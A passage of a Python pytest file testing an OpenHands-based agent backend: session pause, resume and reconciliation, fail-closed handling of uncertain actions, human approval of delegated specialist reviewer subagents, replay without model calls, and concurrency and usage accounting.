        assert any(event.kind == EventKind.SESSION_PAUSED for event in paused.events)
        late_progress = (BackendAgentMessageEvent(message="Late", source_event_id="late"),)
        assert backend._publish_progress(late_progress) == ()
        journal = service.replay_events()
        assert not any(event.kind == EventKind.ERROR_RECORDED for event in journal)
        assert [
            event.payload["content"]
            for event in journal
            if event.kind == EventKind.AGENT_MESSAGE_EMITTED
        ] == ["Progress retained."]
        lifecycle = [event for event in journal if event.kind == EventKind.AGENT_LIFECYCLE_UPDATED]
        assert lifecycle[-1].payload["status"] == "paused"
        if journaled:
            resumed = service.handle(
                _session_command("resume", CommandKind.RESUME), reconcile_before_command=False
            )
            assert any(event.kind == EventKind.SESSION_RESUMED for event in resumed.events)
            assert not release_progress.is_set()
            release_progress.set()
        assert backend.wait_for_idle(2)
        if not journaled:
            final = service.replay_events()
            lifecycle = [
                event for event in final if event.kind == EventKind.AGENT_LIFECYCLE_UPDATED
            ]
            assert lifecycle[-1].payload["status"] == "paused"
    finally:
        release_progress.set()
        conversation.release.set()
        service.close()


def test_real_sdk_continues_at_settled_boundary_without_overlapping_native_runs(
    tmp_path: Path,
) -> None:
    llm = TestLLM.from_messages(
        [_assistant_message("First inspection."), _assistant_message("Second inspection.")]
    )
    backend = _backend(tmp_path, _conversation_factory(tmp_path, llm, tools=[]))
    boundaries: list[tuple[bool, bool]] = []
    emitted: list[BackendEvent] = []
    continuations: list[tuple[BackendEvent, ...]] = []
    finished = Event()

    def publish(events: tuple[BackendEvent, ...]) -> None:
        emitted.extend(events)
        if isinstance(events[-1], BackendExecutionSettledEvent):
            boundaries.append((backend._execution_in_flight(), backend.wait_for_idle(0)))
            if len(boundaries) == 1:
                for _ in range(2):
                    continuations.append(
                        backend.submit_turn(session_id="session-1", prompt="Second authorized turn")
                    )
            else:
                finished.set()

    backend.bind_runtime(event_sink=publish, token_sink=lambda _delta: None)
    try:
        backend.submit_turn(session_id="session-1", prompt="First authorized turn")
        assert finished.wait(5)
        assert backend.wait_for_idle(5)
        assert boundaries == [(False, False), (False, False)]
        assert continuations == [(), ()]
        assert llm.call_count == 2
        assert not any(isinstance(event, BackendErrorEvent) for event in emitted)
        messages: dict[str, BackendAgentMessageEvent] = {}
        for event in emitted:
            if isinstance(event, BackendAgentMessageEvent):
                assert event.source_event_id is not None
                if event.source_event_id in messages:
                    assert messages[event.source_event_id] == event
                messages[event.source_event_id] = event
        assert [event.message for event in messages.values()] == [
            "First inspection.",
            "Second inspection.",
        ]
        replayed = backend.reconcile(session_id="session-1", known_source_event_ids=frozenset())
        assert not any(isinstance(event, BackendExecutionSettledEvent) for event in replayed)
        assert llm.call_count == 2
    finally:
        backend.close()


def test_stale_running_model_turn_fails_closed_without_repeating_provider_work(
    tmp_path: Path,
) -> None:
    conversation = _ControlledConversation()
    conversation.state.execution_status = ConversationExecutionStatus.RUNNING
    backend = _backend(
        tmp_path,
        cast(
            ConversationFactory,
            lambda _event_callback, _token_callback: conversation,
        ),
    )

    events = backend.reconcile(
        session_id="session-1",
        known_source_event_ids=frozenset(),
    )
    assert isinstance(events[0], BackendLifecycleEvent)
    assert events[0].lifecycle == BackendLifecycle.ERROR
    assert any(
        isinstance(event, BackendErrorEvent)
        and event.error_code == BackendErrorCode.AGENT_OUTCOME_UNKNOWN
        for event in events
    )

    resumed = backend.resume(session_id="session-1")
    assert isinstance(resumed[0], BackendErrorEvent)
    assert resumed[0].error_code == BackendErrorCode.AGENT_OUTCOME_UNKNOWN
    submitted = backend.submit_turn(session_id="session-1", prompt="Do not repeat")
    assert isinstance(submitted[0], BackendErrorEvent)
    assert submitted[0].error_code == BackendErrorCode.AGENT_OUTCOME_UNKNOWN
    assert not conversation.started.is_set()

    conversation.state.execution_status = ConversationExecutionStatus.FINISHED
    invalid_resume = backend.resume(session_id="session-1")
    assert isinstance(invalid_resume[0], BackendErrorEvent)
    assert invalid_resume[0].error_code == BackendErrorCode.INVALID_STATE
    backend.close()


def test_interrupted_unmatched_action_requires_explicit_recovery(
    tmp_path: Path,
) -> None:
    conversation = _ControlledConversation()
    conversation.state = _BranchState(conversation.id)
    conversation.state.execution_status = ConversationExecutionStatus.RUNNING
    conversation.state.events = (
        _terminal_action_event("uncertain-action", "uncertain-call", "touch output.txt"),
    )
    backend = _backend(
        tmp_path,
        cast(
            ConversationFactory,
            lambda _event_callback, _token_callback: conversation,
        ),
    )

    events = backend.reconcile(
        session_id="session-1",
        known_source_event_ids=frozenset(),
    )

    assert any(
        isinstance(event, BackendLifecycleEvent) and event.lifecycle == BackendLifecycle.ERROR
        for event in events
    )
    assert any(
        isinstance(event, BackendErrorEvent)
        and event.error_code == BackendErrorCode.ACTION_OUTCOME_UNKNOWN
        for event in events
    )
    assert backend.pending_action_group(session_id="session-1") is None
    blocked_turn = backend.submit_turn(session_id="session-1", prompt="Do not continue")
    blocked_resume = backend.resume(session_id="session-1")
    assert isinstance(blocked_turn[0], BackendErrorEvent)
    assert blocked_turn[0].error_code == BackendErrorCode.ACTION_OUTCOME_UNKNOWN
    assert isinstance(blocked_resume[0], BackendErrorEvent)
    assert blocked_resume[0].error_code == BackendErrorCode.ACTION_OUTCOME_UNKNOWN


def test_background_failure_finishes_in_error_instead_of_running(
    tmp_path: Path,
) -> None:
    conversation = _FailingConversation()
    emitted: list[BackendEvent] = []
    backend = _backend(
        tmp_path,
        cast(
            ConversationFactory,
            lambda _event_callback, _token_callback: conversation,
        ),
    )
    backend.bind_runtime(
        event_sink=lambda events: emitted.extend(events),
        token_sink=lambda _delta: None,
    )

    backend.submit_turn(session_id="session-1", prompt="Fail safely")
    events = _wait_for_lifecycle(backend, BackendLifecycle.ERROR)

    assert any(event.kind == BackendEventKind.ERROR for event in emitted)
    assert all(
        event.lifecycle != BackendLifecycle.RUNNING
        for event in events
        if isinstance(event, BackendLifecycleEvent)
    )
    backend.close()


def test_close_does_not_release_a_worker_that_failed_to_stop(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    conversation = _StubbornConversation()
    backend = _backend(
        tmp_path,
        cast(
            ConversationFactory,
            lambda _event_callback, _token_callback: conversation,
        ),
    )
    backend.submit_turn(session_id="session-1", prompt="Wait")
    assert conversation.started.wait(timeout=2)
    monkeypatch.setattr(
        "heartwood.gateway._openhands_sdk._AGENT_WORKER_SHUTDOWN_TIMEOUT_SECONDS",
        0.01,
    )

    with pytest.raises(OpenHandsSdkError, match="session ownership remains active"):
        backend.close()

    assert not conversation.closed
    conversation.release.set()
    assert conversation.finished.wait(timeout=2)
    backend.close()


def test_close_of_an_active_run_does_not_emit_a_false_worker_error(
    tmp_path: Path,
) -> None:
    conversation = _ControlledConversation()
    emitted: list[BackendEvent] = []
    backend = _backend(
        tmp_path,
        cast(
            ConversationFactory,
            lambda _event_callback, _token_callback: conversation,
        ),
    )
    backend.bind_runtime(
        event_sink=lambda events: emitted.extend(events),
        token_sink=lambda _delta: None,
    )
    backend.submit_turn(session_id="session-1", prompt="Stop cleanly")
    assert conversation.started.wait(timeout=2)

    backend.close()

    assert conversation.closed
    assert not any(
        isinstance(event, BackendErrorEvent) and event.error_code == BackendErrorCode.WORKER_STOPPED
        for event in emitted
    )


def test_view_repair_completion_uses_the_owned_conversation_during_close(
    tmp_path: Path,
) -> None:
    conversation = _ControlledConversation()
    backend = _backend(
        tmp_path,
        cast(
            ConversationFactory,
            lambda _event_callback, _token_callback: conversation,
        ),
    )
    backend.reconcile(session_id="session-1", known_source_event_ids=frozenset())
    conversation.state.execution_status = ConversationExecutionStatus.PAUSED
    with backend._view_repair_lock:
        backend._view_repair_boundary_reached = True
        backend._view_repair_paused_internally = True
    with backend._conversation_lock:
        backend._conversation_closing = True

    assert backend._complete_pending_action_view_repair(cast(BaseConversation, conversation))

    with backend._conversation_lock:
        backend._conversation_closing = False
    backend.close()


def test_closed_backend_does_not_resurrect_its_conversation(tmp_path: Path) -> None:
    conversation = _ControlledConversation()
    factory_calls = 0

    def factory(
        _event_callback: Callable[[OpenHandsEvent], None],
        _token_callback: Callable[[LLMStreamChunk], None],
    ) -> BaseConversation:
        nonlocal factory_calls
        factory_calls += 1
        return cast(BaseConversation, conversation)

    backend = _backend(tmp_path, factory)
    backend.reconcile(session_id="session-1", known_source_event_ids=frozenset())
    backend.close()

    events = backend.reconcile(
        session_id="session-1",
        known_source_event_ids=frozenset(),
    )

    assert factory_calls == 1
    assert conversation.closed
    assert len(events) == 1
    assert isinstance(events[0], BackendErrorEvent)
    assert events[0].error_code == BackendErrorCode.WORKER_STOPPED


def test_conversation_is_created_without_the_conversation_lock_and_closed_if_superseded(
    tmp_path: Path,
) -> None:
    conversation = _ControlledConversation()
    creating, release = Event(), Event()

    def factory(
        _event_callback: Callable[[OpenHandsEvent], None],
        _token_callback: Callable[[LLMStreamChunk], None],
    ) -> BaseConversation:
        # A worker launch journals through the session while this runs.
        creating.set()
        assert release.wait(timeout=5)
        return cast(BaseConversation, conversation)

    backend = _backend(tmp_path, factory)
    created: list[object] = []
    creator = Thread(target=lambda: created.append(_attempt(backend._get_conversation)))
    creator.start()
    try:
        assert creating.wait(timeout=5)
        # Commands take the conversation lock under the session command lock.
        assert backend._conversation_lock.acquire(timeout=1)
        backend._conversation_lock.release()
        with pytest.raises(OpenHandsSdkError, match="starting"):
            backend._get_conversation()
        closing = Thread(target=backend.close)
        closing.start()
        closing.join(timeout=5)
        assert not closing.is_alive()
    finally:
        release.set()
        creator.join(timeout=5)
    assert isinstance(created[0], OpenHandsSdkError)
    assert conversation.closed


def _attempt(call: Callable[[], object]) -> object:
    try:
        return call()
    except Exception as error:
        return error


def test_backend_rejects_conversation_access_while_close_is_in_progress(
    tmp_path: Path,
) -> None:
    conversation = _BlockingShutdownConversation()
    backend = _backend(
        tmp_path,
        cast(
            ConversationFactory,
            lambda _event_callback, _token_callback: conversation,
        ),
    )
    backend.submit_turn(session_id="session-1", prompt="Wait")
    assert conversation.started.wait(timeout=2)
    close_errors: list[Exception] = []

    def close_backend() -> None:
        try:
            backend.close()
        except Exception as error:  # pragma: no cover - asserted below
            close_errors.append(error)

    close_thread = Thread(target=close_backend)
    close_thread.start()
    assert conversation.shutdown_started.wait(timeout=2)

    events = backend.reconcile(
        session_id="session-1",
        known_source_event_ids=frozenset(),
    )

    assert len(events) == 1
    assert isinstance(events[0], BackendErrorEvent)
    assert events[0].error_code == BackendErrorCode.WORKER_STOPPED
    conversation.allow_shutdown.set()
    close_thread.join(timeout=2)
    assert not close_thread.is_alive()
    assert not close_errors
    assert conversation.closed


def test_sequential_specialized_agent_workflow_exposes_parent_lineage(
    tmp_path: Path,
) -> None:
    specialist_name = "research-planner"
    parent_llm = TestLLM.from_messages(
        [
            Message(
                role="assistant",
                content=[TextContent(text="")],
                tool_calls=[
                    MessageToolCall(
                        id="task-call-1",
                        name="task",
                        arguments=(
                            '{"description":"Plan analysis","prompt":"Plan a synthetic '
                            f'cohort analysis","subagent_type":"{specialist_name}"}}'
                        ),
                        origin="completion",
                    )
                ],
            ),
            _assistant_message("Validated analysis plan."),
            _assistant_message("The sequential plan is ready."),
        ]
    )
    backend = OpenHandsSdkBackend(
        profile=_local_profile(),
        workspace=tmp_path / "workspace",
        persistence_dir=tmp_path / "openhands",
        conversation_key="specialist-lineage",
        specialist_catalog=_specialist_catalog(),
        env={},
        conversation_factory=_conversation_factory(
            tmp_path,
            parent_llm,
            tools=[_specialist_tool()],
        ),
    )
    backend._register_specialized_agents()
    backend.submit_turn(session_id="session-1", prompt="Develop an analysis plan")
    group = _wait_for_pending_group(backend)
    continued = backend.resolve_confirmation(
        session_id="session-1",
        action_group_id=group.group_id,
        approved=True,
    )
    events = (*continued, *_wait_for_lifecycle(backend, BackendLifecycle.FINISHED))
    subagents = [event.subagent for event in events if isinstance(event, BackendSubagentEvent)]

    assert {item.status for item in subagents} == {
        BackendSubagentStatus.PROPOSED,
        BackendSubagentStatus.RUNNING,
        BackendSubagentStatus.COMPLETED,
    }
    assert {item.invocation_id for item in subagents} == {group.actions[0].action_id}
    task_ids = {item.task_id for item in subagents if item.task_id is not None}
    assert len(task_ids) == 1
    assert None in {item.task_id for item in subagents}
    assert all(item.parent_session_id == "session-1" for item in subagents)
    assert subagents[0].parent_action_id
    assert parent_llm.call_count == 2
    backend.close()


@pytest.mark.parametrize(
    ("specialist_id", "delegated_prompt", "specialist_result"),
    [
        (
            "research-planner",
            "Plan a synthetic cohort analysis.",
            "Define the cohort, validate denominators, and record assumptions.",
        ),
        (
            "data-quality-reviewer",
            "Review supplied aggregate missingness and duplicate counts.",
            "Verify missingness denominators and resolve duplicate person records.",
        ),
        (
            "cohort-feature-reviewer",
            "Review supplied index dates, windows, and feature definitions.",
            "Resolve index-date ambiguity and verify that features precede outcomes.",
        ),
        (
            "statistical-reviewer",
            "Review a supplied train-test split and held-out model metrics.",
            "Use patient-level splitting and report uncertainty for held-out metrics.",
        ),
        (
            "reproducibility-reviewer",
            "Review supplied revisions, parameters, seeds, and output checks.",
            "Record immutable inputs, the environment lock, seeds, and validation commands.",
        ),
    ],
)
def test_packaged_advisory_specialists_return_output_to_the_parent_agent(
    tmp_path: Path,
    specialist_id: str,
    delegated_prompt: str,
    specialist_result: str,
) -> None:
    llm = TestLLM.from_messages(
        [
            Message(
                role="assistant",
                content=[TextContent(text="")],
                tool_calls=[
                    MessageToolCall(
                        id="packaged-task-call",
                        name="task",
                        arguments=(
                            '{"description":"Review synthetic evidence","prompt":'
                            f'{json.dumps(delegated_prompt)},"subagent_type":'
                            f"{json.dumps(specialist_id)}}}"
                        ),
                        origin="completion",
                    )
                ],
            ),
            _assistant_message(specialist_result),
            _assistant_message("The specialist review was incorporated into the parent task."),
        ]
    )
    backend = OpenHandsSdkBackend(
        profile=_local_profile(),
        workspace=tmp_path / "workspace",
        persistence_dir=tmp_path / "openhands",
        conversation_key="packaged-specialist",
        specialist_catalog=_specialist_catalog(),
        env={},
        conversation_factory=_conversation_factory(
            tmp_path,
            llm,
            tools=[_specialist_tool()],
        ),
    )
    backend._register_specialized_agents()
    backend.submit_turn(session_id="session-1", prompt="Develop an analysis plan")
    group = _wait_for_pending_group(backend)
    continued = backend.resolve_confirmation(
        session_id="session-1",
        action_group_id=group.group_id,
        approved=True,
    )
    events = (*continued, *_wait_for_lifecycle(backend, BackendLifecycle.FINISHED))

    expected_label = _specialist_catalog().role(specialist_id).label
    assert any(
        isinstance(event, BackendSubagentEvent)
        and event.subagent.agent_name == specialist_id
        and event.subagent.role_label == expected_label
        and event.subagent.status == BackendSubagentStatus.COMPLETED
        for event in events
    )
    assert any(
        isinstance(event, BackendAgentMessageEvent)
        and event.message == "The specialist review was incorporated into the parent task."
        for event in events
    )
    assert llm.call_count == 2
    backend.close()


def test_parent_cancels_specialist_delegation_before_the_child_starts(
    tmp_path: Path,
) -> None:
    llm = TestLLM.from_messages(
        [
            Message(
                role="assistant",
                content=[TextContent(text="")],
                tool_calls=[
                    MessageToolCall(
                        id="rejected-specialist-call",
                        name="task",
                        arguments=(
                            '{"description":"Review synthetic evidence","prompt":'
                            '"Review supplied aggregate counts","subagent_type":'
                            '"data-quality-reviewer"}'
                        ),
                        origin="completion",
                    )
                ],
            ),
            _assistant_message("This child response must not be consumed."),
        ]
    )
    backend = OpenHandsSdkBackend(
        profile=_local_profile(),
        workspace=tmp_path / "workspace",
        persistence_dir=tmp_path / "openhands",
        conversation_key="rejected-specialist",
        specialist_catalog=_specialist_catalog(),
        env={},
        conversation_factory=_conversation_factory(
            tmp_path,
            llm,
            tools=[_specialist_tool()],
        ),
    )
    backend._register_specialized_agents()
    backend.submit_turn(session_id="session-1", prompt="Review the aggregates")
    group = _wait_for_pending_group(backend)

    events = backend.resolve_confirmation(
        session_id="session-1",
        action_group_id=group.group_id,
        approved=False,
    )

    assert llm.call_count == 1
    assert all(
        not isinstance(event, BackendSubagentEvent)
        or event.subagent.status != BackendSubagentStatus.COMPLETED
        for event in events
    )
    assert backend.pending_action_group(session_id="session-1") is None
    backend.close()


def test_specialist_resume_fails_closed_until_lineage_is_restart_durable(
    tmp_path: Path,
) -> None:
    llm = TestLLM.from_messages(
        [
            _task_message(
                "initial-review-call",
                description="Review cohort definition",
                prompt="Review the supplied synthetic cohort definition.",
                specialist_id="cohort-feature-reviewer",
            ),
            _assistant_message("The index date needs one explicit tie-breaking rule."),
            _task_message(
                "resumed-review-call",
                description="Review revised cohort",
                prompt="Review the supplied tie-breaking rule and finish the assessment.",
                specialist_id="cohort-feature-reviewer",
                resume="task_00000001",
            ),
        ]
    )
    backend = OpenHandsSdkBackend(
        profile=_local_profile(),
        workspace=tmp_path / "workspace",
        persistence_dir=tmp_path / "openhands",
        conversation_key="resumed-specialist",
        specialist_catalog=_specialist_catalog(),
        env={},
        conversation_factory=_conversation_factory(
            tmp_path,
            llm,
            tools=[_specialist_tool()],
        ),
    )
    backend._register_specialized_agents()
    backend.submit_turn(session_id="session-1", prompt="Review the cohort")
    first_group = _wait_for_pending_group(backend)
    continued = backend.resolve_confirmation(
        session_id="session-1",
        action_group_id=first_group.group_id,
        approved=True,
    )
    deadline = time.monotonic() + 10
    while backend._run_active() and time.monotonic() < deadline:
        time.sleep(0.02)
    events = (
        *continued,
        *backend.reconcile(
            session_id="session-1",
            known_source_event_ids=frozenset(),
        ),
    )

    assert not backend._run_active()
    assert backend.pending_action_group(session_id="session-1") is None
    assert llm.call_count == 2
    conversation = cast(LocalConversation, backend._get_conversation())
    resumed_action = next(
        event
        for event in conversation.state.events
        if isinstance(event, ActionEvent) and event.tool_call_id == "resumed-review-call"
    )
    assert any(
        isinstance(event, BackendConfirmationResolutionEvent)
        and event.tool_call.tool_call_id == resumed_action.id
        and not event.approved
        for event in events
    )
    assert any(
        isinstance(event, BackendSubagentEvent)
        and event.subagent.task_id is not None
        and event.subagent.status == BackendSubagentStatus.COMPLETED
        for event in events
    )
    assert all(
        not isinstance(event, BackendSubagentEvent)
        or event.subagent.invocation_id != resumed_action.id
        or event.subagent.status != BackendSubagentStatus.COMPLETED
        for event in events
    )
    backend.close()


def test_specialist_failure_is_projected_to_the_parent(
    tmp_path: Path,
) -> None:
    llm = TestLLM.from_messages(
        [
            _task_message(
                "failed-review-call",
                description="Review synthetic evidence",
                prompt="Review the supplied synthetic data-quality evidence.",
                specialist_id="data-quality-reviewer",
            ),
            RuntimeError(f"synthetic specialist failure at {tmp_path / 'private.csv'}"),
            _assistant_message("The specialist could not complete the review."),
        ]
    )
    backend = OpenHandsSdkBackend(
        profile=_local_profile(),
        workspace=tmp_path / "workspace",
        persistence_dir=tmp_path / "openhands",
        conversation_key="failed-specialist",
        specialist_catalog=_specialist_catalog(),
        env={},
        conversation_factory=_conversation_factory(
            tmp_path,
            llm,
            tools=[_specialist_tool()],
        ),
    )
    backend._register_specialized_agents()
    backend.submit_turn(session_id="session-1", prompt="Review data quality")
    group = _wait_for_pending_group(backend)
    continued = backend.resolve_confirmation(
        session_id="session-1",
        action_group_id=group.group_id,
        approved=True,
    )
    events = (*continued, *_wait_for_lifecycle(backend, BackendLifecycle.FINISHED))

    assert any(
        isinstance(event, BackendSubagentEvent)
        and event.subagent.agent_name == "data-quality-reviewer"
        and event.subagent.status == BackendSubagentStatus.ERROR
        for event in events
    )
    assert "synthetic specialist failure" not in repr(events)
    persisted = "\n".join(
        path.read_text(encoding="utf-8") for path in (tmp_path / "openhands").rglob("*.json")
    )
    assert "synthetic specialist failure" not in persisted
    assert "private.csv" not in persisted
    backend.close()


@pytest.mark.parametrize("structured_reviews", [False, True])
def test_completed_specialist_workflow_replays_without_model_calls(
    tmp_path: Path,
    structured_reviews: bool,
) -> None:
    conversation_id = uuid.uuid4()
    persistence_dir = tmp_path / "openhands"
    first_llm = TestLLM.from_messages(
        [
            Message(
                role="assistant",
                content=[TextContent(text="")],
                tool_calls=[
                    MessageToolCall(
                        id="replayed-specialist-call",
                        name="task",
                        arguments=(
                            '{"description":"Review cohort timing","prompt":'
                            '"Review supplied synthetic index dates","subagent_type":'
                            '"cohort-feature-reviewer"}'
                        ),
                        origin="completion",
                    )
                ],
            ),
            _specialist_result(
                "The supplied feature windows avoid outcome leakage.", structured_reviews
            ),
            _assistant_message("The cohort review is complete."),
        ]
    )
    first = OpenHandsSdkBackend(
        profile=_local_profile(),
        workspace=tmp_path / "workspace",
        persistence_dir=persistence_dir,
        conversation_key="specialist-replay",
        specialist_catalog=_specialist_catalog(),
        env={},
        conversation_factory=_conversation_factory(
            tmp_path,
            first_llm,
            tools=[_specialist_tool(structured_reviews=structured_reviews)],
            conversation_id=conversation_id,
            persistence_dir=persistence_dir,
        ),
    )
    first._register_specialized_agents()
    if structured_reviews:
        (tmp_path / "workspace").mkdir(exist_ok=True)
        review_gateway = SessionGateway(project=ProjectContext(tmp_path / "workspace"), env={})
        (tmp_path / "workspace/analysis.py").write_text("def incomplete(\n")
        review_snapshot = review_gateway.prepare_research_review({"program": "analysis.py"})

    def run_review(
        journal: SessionService, backend: OpenHandsSdkBackend, review_id: str, prompt: str
    ) -> tuple[BackendEvent, ...]:
        journal.handle(_session_command(review_id, CommandKind.CHAT, prompt=prompt))
        group = _wait_for_pending_group(backend)
        assert backend.wait_for_idle(10)
        journal.handle(
            _session_command(
                f"approve-{review_id}",
                CommandKind.APPROVE,
                target_type="action-set",
                target_id=group.group_id,
            )
        )
        assert backend.wait_for_idle(10)
        return _wait_for_lifecycle(backend, BackendLifecycle.FINISHED)

    journal_root = tmp_path / "review-journal"
    first_journal = SessionService.local_default(
        journal_root, session_id="session-1", backend=first, env={}
    )
    try:
        run_review(first_journal, first, "native-review", "Review cohort timing")
        first_task_usage = {
            key: value.model_dump(mode="json")
            for key, value in first._get_conversation().conversation_stats.usage_to_metrics.items()
            if key.startswith("task:")
        }
        assert len(first_task_usage) == 1
    finally:
        first_journal.close()

    restored_llm = TestLLM.from_messages(
        [
            _task_message(
                "second-specialist-call",
                description="Review the revised cohort",
                prompt="Review the revised synthetic index-date definition.",
                specialist_id="cohort-feature-reviewer",
            ),
            _specialist_result(
                "The revised definition has no temporal leakage.", structured_reviews
            ),
            _assistant_message("The second cohort review is complete."),
        ]
    )
    restored = OpenHandsSdkBackend(
        profile=_local_profile(),
        workspace=tmp_path / "workspace",
        persistence_dir=persistence_dir,
        conversation_key="specialist-replay",
        specialist_catalog=_specialist_catalog(),
        env={},
        conversation_factory=_conversation_factory(
            tmp_path,
            restored_llm,
            tools=[_specialist_tool(structured_reviews=structured_reviews)],
            conversation_id=conversation_id,
            persistence_dir=persistence_dir,
        ),
    )

    restored_journal = SessionService.local_default(
        journal_root, session_id="session-1", backend=restored, env={}
    )
    restored_journal.reconcile()
    replayed = restored.reconcile(
        session_id="session-1",
        known_source_event_ids=frozenset(),
    )

    assert restored_llm.call_count == 0
    expected_label = _specialist_catalog().role("cohort-feature-reviewer").label
    completed_review = next(
        event.subagent
        for event in replayed
        if isinstance(event, BackendSubagentEvent)
        and event.subagent.status == BackendSubagentStatus.COMPLETED
    )
    if structured_reviews:
        assert completed_review.review_proposals is not None
        assert completed_review.review_proposals.candidates[0].candidate_id == "syntax-1"
        from heartwood.core_adapter.workflow_review import assess_workflow_review
        from heartwood.gateway._research_evaluation import ResearchStageEvaluator
        from heartwood.schemas.review import ResearchReviewRun

        try:
            record = ResearchReviewRun(
                review_id="native-review",
                snapshot=review_snapshot,
                reviewer_ids=("cohort-feature-reviewer",),
                started_sequence=0,
            )
            assessed = assess_workflow_review(
                record,
                restored_journal.replay_events(),
                ResearchStageEvaluator(review_gateway.workspace_inspector),
            )
            assert assessed.status == "assessed"
            assert assessed.assessment is not None
            assert assessed.assessment.findings[0].verification == "verified"
            assert restored_llm.call_count == 0
        finally:
            review_gateway.stop()
    else:
        assert completed_review.review_proposals is None
    assert any(
        isinstance(event, BackendSubagentEvent)
        and event.subagent.agent_name == "cohort-feature-reviewer"
        and event.subagent.role_label == expected_label
        and event.subagent.status == BackendSubagentStatus.COMPLETED
        for event in replayed
    )
    assert any(
        isinstance(event, BackendAgentMessageEvent)
        and event.message == "The cohort review is complete."
        for event in replayed
    )
    completed = run_review(
        restored_journal, restored, "revised-review", "Review the revised cohort"
    )
    task_usage = {
        key: value.model_dump(mode="json")
        for key, value in restored._get_conversation().conversation_stats.usage_to_metrics.items()
        if key.startswith("task:")
    }
    assert len(task_usage) == 2
    assert all(task_usage[key] == value for key, value in first_task_usage.items())
    completed_tasks = {
        event.subagent.task_id
        for event in (*replayed, *completed)
        if isinstance(event, BackendSubagentEvent)
        and event.subagent.status == BackendSubagentStatus.COMPLETED
    }
    assert len(completed_tasks) == 2
    assert restored_llm.call_count == 2
    restored_journal.close()


@pytest.mark.parametrize("workers", [1, 2])
@pytest.mark.parametrize("partial_failure", [False, True])
@pytest.mark.parametrize("scoped", [False, True])
def test_native_specialist_task_concurrency_preserves_results_and_approval(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    workers: int,
    partial_failure: bool,
    scoped: bool,
    parallel_review_plan: ParallelReviewPlan,
) -> None:
    from openhands.sdk.llm.llm_registry import RegistryEvent
    from openhands.tools.task.manager import TaskManager

    active = 0
    maximum_active = 0
    calls = 0
    authorizations: list[tuple[str, ...]] = []
    lock = Lock()
    barrier = Barrier(workers)
    run = TaskManager._run_until_finished

    def authorize(actions: Sequence[ActionEvent]) -> ParallelReviewPlan | None:
        authorizations.append(tuple(action.tool_call_id for action in actions))
        return parallel_review_plan if workers == 2 else None

    def inspect_overlap(
        manager: TaskManager, task_id: str, conversation: LocalConversation
    ) -> None:
        nonlocal active, maximum_active, calls
        with lock:
            active += 1
            calls += 1
            maximum_active = max(maximum_active, active)
        try:
            barrier.wait(timeout=10)
            run(manager, task_id, conversation)
        finally:
            with lock:
                active -= 1
            # TestLLM has no provider accounting; supply a known native usage report.
            conversation.conversation_stats.register_llm(RegistryEvent(llm=conversation.agent.llm))
            metrics = conversation.conversation_stats.get_metrics_for_usage(
                conversation.agent.llm.usage_id
            )
            metrics.add_token_usage(11, 7, 0, 0, 32_768, task_id)
            metrics.add_cost(0.01)

    monkeypatch.setattr(TaskManager, "_run_until_finished", inspect_overlap)
    reviewers = ("data-quality-reviewer", "statistical-reviewer")
    messages = [
        _task_message(
            f"review-{index}",
            description="Review supplied evidence",
            prompt="Review only the supplied synthetic aggregate evidence.",
            specialist_id=reviewer,
        )
        for index, reviewer in enumerate(reviewers)
    ]
    llm = TestLLM.from_messages(
        [
            Message(
                role="assistant",
                content=[],
                tool_calls=[call for message in messages for call in (message.tool_calls or [])],
            ),
            RuntimeError("Synthetic private review failure")
            if partial_failure
            else _specialist_result("Review of supplied evidence complete.", True),
            _specialist_result("Review of supplied evidence complete.", True),
            _assistant_message("Both advisory results are ready for independent checks."),
        ]
    )
    conversation_id = uuid.uuid4()
    backend = OpenHandsSdkBackend(
        profile=_local_profile(),
        workspace=tmp_path / "workspace",
        persistence_dir=tmp_path / "openhands",
        conversation_key="parallel-conformance",
        specialist_catalog=_specialist_catalog(),
        review_batch_authorizer=authorize if scoped else None,
        env={},
        conversation_factory=_conversation_factory(
            tmp_path,
            llm,
            tools=[_specialist_tool(structured_reviews=True)],
            tool_concurrency_limit=1 if scoped else workers,
            conversation_id=conversation_id,
        ),
    )
    try:
        backend._register_specialized_agents()
        backend.submit_turn(session_id="session-1", prompt="Review the synthetic evidence.")
        group = _wait_for_pending_group(backend)
        assert len(group.actions) == 2
        assert calls == 0
        assert authorizations == []
        observed = backend.evaluation_observation(
            platform="generic", policy_fingerprint="a" * 64, action_review="review-all"
        )
        assert observed.tool_concurrency == (1 if scoped else workers)
        assert observed.scoped_advisory_reviews == scoped
        assert observed.specialist_catalog_fingerprint == _specialist_catalog().fingerprint
        backend.resolve_confirmation(
            session_id="session-1", action_group_id=group.group_id, approved=True
        )
        _wait_for_lifecycle(backend, BackendLifecycle.FINISHED)
        events = backend.reconcile(session_id="session-1", known_source_event_ids=frozenset())
        completed = [
            event.subagent
            for event in events
            if isinstance(event, BackendSubagentEvent)
            and event.subagent.status == BackendSubagentStatus.COMPLETED
        ]
        assert maximum_active == workers
        assert calls == 2
        assert authorizations == ([("review-0", "review-1")] if scoped else [])
        terminal = [
            event.subagent
            for event in events
            if isinstance(event, BackendSubagentEvent)
            and event.subagent.status
            in {BackendSubagentStatus.COMPLETED, BackendSubagentStatus.ERROR}
        ]
        assert {item.agent_name for item in terminal} == set(reviewers)
        assert len({item.task_id for item in terminal}) == 2
        assert len(completed) == (1 if partial_failure else 2)
        intervals = [item.native_execution for item in terminal]
        assert len(intervals) == 2
        first_interval, second_interval = intervals
        assert first_interval is not None
        assert second_interval is not None
        assert (first_interval.overlap_seconds(second_interval) > 0) == (workers == 2)
        assert all(item.review_proposals is not None for item in completed)
        assert "Synthetic private review failure" not in repr(events)
        assert (
            len(
                [
                    key
                    for key in backend._get_conversation().conversation_stats.usage_to_metrics
                    if key.startswith("task:")
                ]
            )
            == 2
        )
        assert active == 0
        usage = backend._get_conversation().conversation_stats.get_combined_metrics().get_snapshot()
        assert usage.accumulated_token_usage is not None
        assert usage.accumulated_token_usage.prompt_tokens == 22
        assert usage.accumulated_token_usage.completion_tokens == 14
        assert usage.accumulated_cost == pytest.approx(0.02)
    finally:
        barrier.abort()
        backend.close()
    empty = TestLLM.from_messages([])
    restored = OpenHandsSdkBackend(
        profile=_local_profile(),
        workspace=tmp_path / "workspace",
        persistence_dir=tmp_path / "openhands",
        conversation_key="parallel-conformance",
        specialist_catalog=_specialist_catalog(),
        review_batch_authorizer=authorize if scoped else None,
        env={},
        conversation_factory=_conversation_factory(
            tmp_path,
            empty,
            tools=[_specialist_tool(structured_reviews=True)],
            tool_concurrency_limit=1 if scoped else workers,
            conversation_id=conversation_id,
